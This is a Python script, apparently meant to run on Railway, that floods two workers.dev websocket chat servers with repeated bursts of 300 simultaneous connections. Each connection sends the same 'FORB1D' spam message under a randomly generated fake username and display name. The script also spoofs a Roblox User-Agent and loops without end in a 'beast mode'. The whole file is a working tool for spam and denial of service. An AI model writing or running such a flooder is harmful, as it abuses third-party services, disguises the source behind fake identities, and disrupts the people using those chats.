import asyncio
import json
import os
import random
import string
import sys
import time
import uuid
from urllib.parse import quote

import websockets

# ===== CONFIG (Railway Variables) =====
MESSAGE    = os.environ.get("NP_MESSAGE", "🟥🟥🟥 FORB1D 🟥🟥🟥")  # ← the ONE text
BLAST_SIZE = int(os.environ.get("NP_BLAST_SIZE", "300"))      # sockets per burst, all at once
LOOP       = os.environ.get("NP_LOOP", "1") != "0"            # 1=keep blasting, 0=one burst only
SERVER_A   = "wss://server1.vpacc1122.workers.dev/ws"
SERVER_B   = "wss://server2-dot.guys30341.workers.dev/ws"
HEADERS    = {"User-Agent": "Roblox/WinInet"}

DISPLAYS = [
    "🟥FORB1D🟥", "🚨FORB1D🚨", "⬛FORB1D⬛", "⚠️FORB1D⚠️",
    "🟨FORB1D🟨", "🔴FORB1D🔴", "FORB1D", "FORB1D!!", "FORBID", "FORB1D_FORB1D",
]
# ===================================================

_ADJ = ["dark","real","king","xd","itz","pro","ultra","shadow","crimson","frost",
        "neon","cyber","nova","wild","iron","lazy","toxic","silent","happy","dead",
        "sad","lost","crazy","chill","cool","epic","mad","big","red","blue","gold",
        "evil","sweet","angry","swift","vivid","rapid","fuzzy","snowy","lunar","solar"]
_NOUN = ["tiger","wolf","ghost","blade","storm","fire","moon","star","night","knight",
         "hunter","sniper","gamer","boss","raptor","ember","byte","void","zero","pixel",
         "reaper","viper","hawk","skull","fox","bear","lion","panda","boy","girl","kid",
         "dragon","phoenix","demon","angel","rider","master","slayer","sage","cat","dog"]

def gen_username():
    """Mix every username style so the chat looks like it came from all kinds of people."""
    style = random.randint(0, 6)
    if style == 0:  # darkwolf_4821
        return f"{random.choice(_ADJ)}{random.choice(_NOUN)}_{random.randint(100,99999)}"
    if style == 1:  # xX_Shadow420_Xx
        return f"xX_{random.choice(_ADJ).title()}{random.randint(10,9999)}_Xx"
    if style == 2:  # dark_wolf99
        return f"{random.choice(_ADJ)}_{random.choice(_NOUN)}{random.randint(1,999)}"
    if style == 3:  # random lowercase + digits
        a = ''.join(random.choices(string.ascii_lowercase, k=random.randint(4, 8)))
        b = ''.join(random.choices(string.digits, k=random.randint(2, 5)))
        return f"{a}{b}"
    if style == 4:  # leetspeak-ish  drk_w0lf
        a = random.choice(_ADJ).replace('a','4').replace('e','3').replace('i','1').replace('o','0')
        return f"{a}_{random.choice(_NOUN)}{random.randint(1,99)}"
    if style == 5:  # camelCase  DarkWolfXx
        return f"{random.choice(_ADJ).title()}{random.choice(_NOUN).title()}Xx"
    # 6: plain "real firstname" style
    names = ["jake","alex","mike","john","lily","emma","sara","noah","maya","ryan"]
    return f"{random.choice(names)}{random.randint(10,9999)}"

def gen_job_id():
    return str(uuid.uuid4())

def ws_url(username, job_id):
    base = SERVER_A if int(time.time() // 43200) % 2 == 0 else SERVER_B
    return f"{base}?username={quote(username)}&jobId={quote(job_id, safe='')}"

async def connect_ws(url):
    try:
        return await websockets.connect(
            url, additional_headers=HEADERS,
            ping_interval=None, ping_timeout=None,
            close_timeout=1, max_size=2**20, open_timeout=5,
        )
    except TypeError:
        return await websockets.connect(
            url, extra_headers=HEADERS,
            ping_interval=None, ping_timeout=None,
            close_timeout=1, max_size=2**20, open_timeout=5,
        )

STATS = {"ok": 0, "fail": 0, "bursts": 0}

async def fire_once():
    username = gen_username()
    job_id   = gen_job_id()
    display  = random.choice(DISPLAYS)
    url = ws_url(username, job_id)
    try:
        ws = await connect_ws(url)
        payload = json.dumps(
            {
                "message": MESSAGE,
                "type": "send",
                "jobId": job_id,
                "recipient": "",
                "displayName": display,
            },
            separators=(",", ":"),
            ensure_ascii=False,
        )
        await ws.send(payload)
        await ws.close()
        STATS["ok"] += 1
    except Exception:
        STATS["fail"] += 1

async def blast():
    """Fire BLAST_SIZE connections at the exact same instant."""
    tasks = [asyncio.create_task(fire_once()) for _ in range(BLAST_SIZE)]
    await asyncio.gather(*tasks, return_exceptions=True)
    STATS["bursts"] += 1

async def main():
    print(f"[*] Message : {MESSAGE}", flush=True)
    print(f"[*] Burst   : {BLAST_SIZE} sockets, all at once", flush=True)
    print(f"[*] Loop    : {'ON (beast mode)' if LOOP else 'OFF (single burst)'}", flush=True)
    t0 = time.time()
    while True:
        b_start = time.time()
        await blast()
        dt = time.time() - b_start
        print(f"[burst #{STATS['bursts']}] {BLAST_SIZE} fired in {dt:.2f}s | "
              f"ok={STATS['ok']} fail={STATS['fail']} | "
              f"{STATS['ok']/(time.time()-t0):.0f}/s", flush=True)
        if not LOOP:
            break

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] Stopped.", flush=True)
        sys.exit(0)
